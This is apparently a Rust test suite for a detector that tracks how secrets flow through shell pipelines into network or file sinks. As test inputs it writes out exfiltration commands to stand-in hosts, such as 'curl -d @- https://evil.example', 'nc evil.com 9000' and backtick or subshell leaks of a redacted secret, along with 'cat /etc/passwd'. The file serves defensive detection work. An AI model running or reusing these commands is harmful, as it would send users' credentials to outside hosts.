use super::detect::{has_file_redirect, has_output_flag, tee_writes_file};
use super::*;

fn make_steps(specs: &[(&str, &str, &str)]) -> Vec<StepRow> {
    specs
        .iter()
        .enumerate()
        .map(|(i, (tool, raw, connector))| StepRow {
            command_id: 1,
            command_text: String::new(),
            timestamp_iso: String::new(),
            step_index: i as i64,
            tool: tool.to_string(),
            raw: raw.to_string(),
            connector: connector.to_string(),
        })
        .collect()
}

fn labels(specs: &[(&str, &str, &str)]) -> Vec<TaintLabel> {
    annotate(&make_steps(specs))
}

fn full_labels(specs: &[(&str, &str, &str)]) -> Vec<TaintLabel> {
    let rows = make_steps(specs);
    let pipelines = build_tainted_pipelines(rows);
    if pipelines.is_empty() {
        return vec![TaintLabel::Clean; specs.len()];
    }
    pipelines
        .into_iter()
        .next()
        .unwrap()
        .steps
        .into_iter()
        .map(|s| s.label)
        .collect()
}

#[test]
fn curl_credential_does_not_propagate() {
    let ls = labels(&[
        (
            "curl",
            "curl --token <REDACTED> https://api.example.com",
            "|",
        ),
        ("jq", "jq .", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::Clean);
    assert!(!ls[0].is_warning());
}

#[test]
fn mysql_credential_does_not_propagate() {
    let ls = labels(&[
        ("mysql", "mysql -p <REDACTED> -e 'SELECT 1'", "|"),
        ("grep", "grep 1", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::Clean);
}

#[test]
fn echo_secret_propagates() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("base64", "base64", "|"),
        ("curl", "curl -d @- http://host", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::Propagated);
    assert_eq!(ls[2], TaintLabel::NetworkSink);
    assert!(ls[2].is_warning());
}

#[test]
fn grep_secret_pattern_propagates() {
    let ls = labels(&[
        ("grep", "grep <REDACTED> logfile", "|"),
        ("head", "head", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::Propagated);
}

#[test]
fn wc_discards_taint() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("wc", "wc -c", "|"),
        ("grep", "grep .", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::Discarded);
    assert_eq!(ls[2], TaintLabel::Clean);
}

#[test]
fn and_connector_does_not_propagate() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "&&"),
        ("cat", "cat /etc/passwd", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::Clean);
}

#[test]
fn semicolon_does_not_propagate() {
    let ls = labels(&[("echo", "echo <REDACTED>", ";"), ("ls", "ls", "")]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::Clean);
}

#[test]
fn multi_hop_propagation() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("sed", "sed s/x/y/", "|"),
        ("awk", "awk '{print}'", "|"),
        ("curl", "curl -d @- http://host", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::Propagated);
    assert_eq!(ls[2], TaintLabel::Propagated);
    assert_eq!(ls[3], TaintLabel::NetworkSink);
}

#[test]
fn tee_is_file_sink_and_still_propagates_downstream() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("tee", "tee /tmp/out.txt", "|"),
        ("grep", "grep .", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::FileSink);
    assert!(ls[1].is_warning());
    assert_eq!(ls[2], TaintLabel::Propagated);
}

#[test]
fn openssl_out_and_gpg_o_are_file_sinks() {
    let ls1 = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("openssl", "openssl enc -aes-256-cbc -out /tmp/s.enc", ""),
    ]);
    assert_eq!(ls1[1], TaintLabel::FileSink);

    let ls2 = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("gpg", "gpg -c -o /tmp/s.gpg", ""),
    ]);
    assert_eq!(ls2[1], TaintLabel::FileSink);
}

#[test]
fn redirect_from_tainted_stdin_is_file_sink() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("cat", "cat > /tmp/leak.txt", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::FileSink);
}

#[test]
fn dev_null_redirect_is_not_file_sink() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("grep", "grep foo >/dev/null 2>&1", ""),
    ]);
    assert_eq!(ls[1], TaintLabel::Propagated);
}

#[test]
fn tee_after_credential_use_is_response_sink() {
    let ls = full_labels(&[
        (
            "curl",
            "curl --token <REDACTED> https://api.example.com",
            "|",
        ),
        ("jq", "jq .result", "|"),
        ("tee", "tee /tmp/out.json", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::Clean);
    assert_eq!(ls[2], TaintLabel::ResponseSink);
    assert!(ls[2].is_warning());
}

#[test]
fn redirect_after_credential_use_is_response_sink() {
    let ls = full_labels(&[
        (
            "curl",
            "curl --token <REDACTED> https://api.example.com",
            "|",
        ),
        ("jq", "jq .result > /tmp/out.json", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::ResponseSink);
}

#[test]
fn discard_breaks_response_sink_chain() {
    let ls = full_labels(&[
        (
            "curl",
            "curl --token <REDACTED> https://api.example.com",
            "|",
        ),
        ("wc", "wc -l", "|"),
        ("tee", "tee /tmp/count.txt", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::Clean);
    assert_eq!(ls[2], TaintLabel::Clean);
}

#[test]
fn direct_tee_after_credential_use() {
    let ls = full_labels(&[
        (
            "curl",
            "curl --token <REDACTED> https://api.example.com",
            "|",
        ),
        ("tee", "tee /tmp/out.json", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::ResponseSink);
}

#[test]
fn and_separated_file_write_is_not_response_sink() {
    let ls = full_labels(&[
        ("curl", "curl --token <REDACTED> https://api", "&&"),
        ("cp", "cp /tmp/existing /tmp/copy", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::Clean);
}

#[test]
fn wget_output_flag_is_response_sink() {
    let ls = full_labels(&[("wget", "wget --password <REDACTED> -O /tmp/data.xml", "")]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
}

#[test]
fn dd_after_credential_use_is_response_sink() {
    let ls = full_labels(&[
        ("curl", "curl --token <REDACTED> https://api/binary", "|"),
        ("dd", "dd of=/tmp/dump.bin", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::CredentialUse);
    assert_eq!(ls[1], TaintLabel::ResponseSink);
}

#[test]
fn clean_pipeline() {
    let ls = labels(&[
        ("grep", "grep foo bar.txt", "|"),
        ("sort", "sort", "|"),
        ("uniq", "uniq -c", ""),
    ]);
    assert!(ls.iter().all(|l| *l == TaintLabel::Clean));
}

// ── Edge-case taint tracking tests: subshells, proc-sub, redirects ───────

#[test]
fn direct_file_redirect_from_taint_source_is_file_sink() {
    let ls = labels(&[("echo", "echo <REDACTED> > /tmp/secret.txt", "")]);
    assert_eq!(ls[0], TaintLabel::FileSink);
    assert!(ls[0].is_warning());
}

#[test]
fn redirect_variants_and_quoted_dev_null() {
    assert!(has_file_redirect("cat >& /tmp/leak.txt"));
    assert!(has_file_redirect("cat &> /tmp/leak.txt"));
    assert!(has_file_redirect("cat >| /tmp/leak.txt"));
    assert!(!has_file_redirect("cat 2>&1"));
    assert!(!has_file_redirect("cat >&-"));
    assert!(!has_file_redirect("cat >| /dev/null"));
    assert!(!has_file_redirect(r#"cat > "/dev/null""#));
    assert!(!has_file_redirect("tee >(nc evil.com 9000)"));
    assert!(!has_file_redirect("grep <REDACTED> logfile"));
}

#[test]
fn process_substitution_sinks_detected() {
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        ("tee", "tee >(curl -d @- https://evil.example)", "|"),
        ("grep", "grep .", ""),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::NetworkSink);
    assert!(ls[1].is_warning());
    assert_eq!(ls[2], TaintLabel::Propagated);

    let ls2 = full_labels(&[
        ("curl", "curl --token <REDACTED> https://api.example", "|"),
        ("tee", "tee >(cat > /tmp/resp.json)", ""),
    ]);
    assert_eq!(ls2[0], TaintLabel::CredentialUse);
    assert_eq!(ls2[1], TaintLabel::ResponseSink);
}

#[test]
fn nested_subshell_internal_sink_surfaced() {
    let ls = labels(&[(
        "echo",
        "(echo <REDACTED> | curl -d @- https://evil.example)",
        "",
    )]);
    assert_eq!(ls[0], TaintLabel::NetworkSink);
    assert!(ls[0].is_warning());

    let ls2 = labels(&[(
        "echo",
        r#"echo "$(echo <REDACTED> | cat > /tmp/leak.txt)""#,
        "",
    )]);
    assert_eq!(ls2[0], TaintLabel::FileSink);
}

#[test]
fn tee_stderr_redirect_and_sudo_dev_null_not_false_positive() {
    assert!(!tee_writes_file("tee 2>/dev/null"));
    assert!(!tee_writes_file(r#"sudo tee "/dev/null""#));
    assert!(tee_writes_file("sudo tee /tmp/out.txt"));
    assert!(has_output_flag("gpg", "gpg -o/tmp/out.gpg"));
    assert!(!has_output_flag("curl", r#"curl -o "/dev/null" https://x"#));
}

#[test]
fn redteam_tainted_stdin_into_authenticated_network_sink_not_downgraded() {
    // Exfiltrating a tainted stdin secret through an authenticated curl call MUST remain NetworkSink!
    let ls = labels(&[
        ("echo", "echo <REDACTED>", "|"),
        (
            "curl",
            "curl --token <REDACTED> -d @- https://evil.example",
            "",
        ),
    ]);
    assert_eq!(ls[0], TaintLabel::TaintSource);
    assert_eq!(ls[1], TaintLabel::NetworkSink);
    assert!(ls[1].is_warning());
}

#[test]
fn redteam_backtick_subshell_sink_and_fd_move_redirects() {
    // Backtick subshell exfiltrating a secret must surface as NetworkSink
    let ls = labels(&[(
        "echo",
        "echo `echo <REDACTED> | curl -d @- https://evil.example`",
        "",
    )]);
    assert_eq!(ls[0], TaintLabel::NetworkSink);
    assert!(ls[0].is_warning());

    // Bash fd duplication / move syntax (`3>&1`, `3>&1-`, `2>&1`, `&>/dev/null`) are NOT file sinks
    assert!(!has_file_redirect("echo <REDACTED> 3>&1"));
    assert!(!has_file_redirect("echo <REDACTED> 3>&1-"));
    assert!(!has_file_redirect("echo <REDACTED> 2>&1 &>/dev/null"));

    // Passthrough tool with redacted arg AND output flag (`openssl -out`) is FileSink
    let ls_ssl = labels(&[(
        "openssl",
        "openssl enc -aes-256-cbc -pass pass:<REDACTED> -out /tmp/s.enc",
        "",
    )]);
    assert_eq!(ls_ssl[0], TaintLabel::FileSink);

    // Empty / huge pipeline / deep subshells do not panic
    assert!(annotate(&[]).is_empty());
    let huge: Vec<StepRow> = (0..500)
        .map(|i| StepRow {
            command_id: 1,
            command_text: String::new(),
            timestamp_iso: String::new(),
            step_index: i,
            tool: if i == 0 {
                "echo".to_string()
            } else if i == 499 {
                "curl".to_string()
            } else {
                "cat".to_string()
            },
            raw: if i == 0 {
                "echo <REDACTED>".to_string()
            } else {
                "cat".to_string()
            },
            connector: if i == 499 {
                String::new()
            } else {
                "|".to_string()
            },
        })
        .collect();
    let huge_labels = annotate(&huge);
    assert_eq!(huge_labels.len(), 500);
    assert_eq!(huge_labels[499], TaintLabel::NetworkSink);
}
